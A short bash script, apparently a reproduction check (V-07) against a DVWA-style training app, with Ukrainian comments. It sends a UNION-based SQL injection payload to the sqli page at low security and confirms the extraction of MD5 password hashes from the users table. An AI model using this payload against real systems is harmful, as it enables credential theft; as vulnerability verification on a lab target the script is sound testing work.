#!/usr/bin/env bash
# V-07 CWE-89 (+ CWE-916): SQL-ін'єкція → витяг MD5-хешів паролів (sqli, low).
set -euo pipefail; cd "$(dirname "$0")"; source ./_lib.sh
JAR=$(mktemp); trap 'rm -f "$JAR"' EXIT
login "$JAR"; set_level "$JAR" low
echo "[V-07] GET sqli  id=\"' UNION SELECT user, password FROM users-- -\"  (security=low)"
RESP=$(curl -s -b "$JAR" -G "$BASE/vulnerabilities/sqli/" \
  --data-urlencode "id=' UNION SELECT user, password FROM users-- -" --data-urlencode "Submit=Submit")
echo "$RESP" | sed -n '/<pre>/,/<\/pre>/p' | sed 's/<[^>]*>//g' | grep -iE 'Surname|name' | head -20
if echo "$RESP" | grep -qiE 'Surname: [0-9a-f]{32}'; then echo "[V-07] ПІДТВЕРДЖЕНО: витягнуто MD5-хеші паролів із таблиці users"; else echo "[V-07] не відтворено (ймовірно, виправлено)"; exit 1; fi
